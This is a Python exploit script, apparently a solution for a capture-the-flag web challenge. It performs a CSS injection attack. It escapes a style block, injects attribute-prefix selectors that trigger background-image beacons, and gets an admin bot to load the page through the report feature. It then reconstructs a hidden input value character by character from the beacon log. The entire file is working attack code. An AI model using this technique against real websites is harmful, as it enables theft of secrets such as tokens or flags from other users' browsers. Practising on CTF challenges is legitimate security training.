import requests, time, sys, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()

def req(method, url, **kw):
    for _ in range(12):
        try:
            return s.request(method, url, timeout=15, **kw)
        except Exception as e:
            print("retry", method, url, e, flush=True)
            time.sleep(1.5)
    raise RuntimeError("giving up on " + url)

req("GET", BASE + "/")

def esc(c):
    return c.replace('\\', '\\\\').replace('"', '\\"')

FULL_CHARSET = string.ascii_letters + string.digits + "{}_-.:/,+=!?@#$%^&*()[]|~`';\" "

def test_chars(prefix, charset):
    r = req("POST", BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    nid = int(r.headers["Location"].rsplit("/", 1)[-1]) + 1
    rules = []
    for i, c in enumerate(charset):
        val = esc(prefix) + esc(c)
        rules.append(f'body:has(*[value^="{val}"]:not([name="id"])){{background-image:url(/px/{nid}?c={i})}}')
    css = "".join(rules)
    payload = f'/* </style><style>{css}</style><style> */ x{{color:red}}'
    r2 = req("POST", BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    got = int(r2.headers["Location"].rsplit("/", 1)[-1])
    assert got == nid, (got, nid)
    req("POST", BASE + "/report", data={"id": got})
    time.sleep(3)
    data = req("GET", f"{BASE}/post/{got}/views").json()
    hits = []
    for e in data:
        if "?c=" in e["beacon"]:
            hits.append(charset[int(e["beacon"].split("?c=")[1])])
    return hits

def test_exact(prefix):
    r = req("POST", BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    nid = int(r.headers["Location"].rsplit("/", 1)[-1]) + 1
    sel = f'body:has(*[value="{esc(prefix)}"]:not([name="id"]))'
    css = f'{sel}{{background-image:url(/px/{nid}?c=exact)}}'
    payload = f'/* </style><style>{css}</style><style> */ x{{color:red}}'
    r2 = req("POST", BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    got = int(r2.headers["Location"].rsplit("/", 1)[-1])
    assert got == nid
    req("POST", BASE + "/report", data={"id": got})
    time.sleep(3)
    data = req("GET", f"{BASE}/post/{got}/views").json()
    return any("?c=exact" in e["beacon"] for e in data)

def find_next(prefix):
    # Strategy: alternate full-set attempts with chunked attempts, check exact periodically.
    for round_i in range(30):
        hits = test_chars(prefix, FULL_CHARSET)
        if hits:
            return hits[0]
        print(f"  full-set miss #{round_i}", flush=True)
        if round_i % 4 == 3:
            if test_exact(prefix):
                return None  # signals complete
        if round_i % 3 == 2:
            # try chunked as a different access pattern
            chunk_size = 15
            for i in range(0, len(FULL_CHARSET), chunk_size):
                chunk = FULL_CHARSET[i:i+chunk_size]
                hits = test_chars(prefix, chunk)
                if hits:
                    return hits[0]
    return "STUCK"

def main():
    prefix = sys.argv[1] if len(sys.argv) > 1 else ""
    for it in range(200):
        c = find_next(prefix)
        if c is None:
            print("COMPLETE MATCH FOUND:", repr(prefix), flush=True)
            return
        if c == "STUCK":
            print("STUCK at", repr(prefix), flush=True)
            return
        prefix += c
        print("progress:", repr(prefix), flush=True)
    print("FINAL (max iters):", repr(prefix), flush=True)

if __name__ == "__main__":
    main()
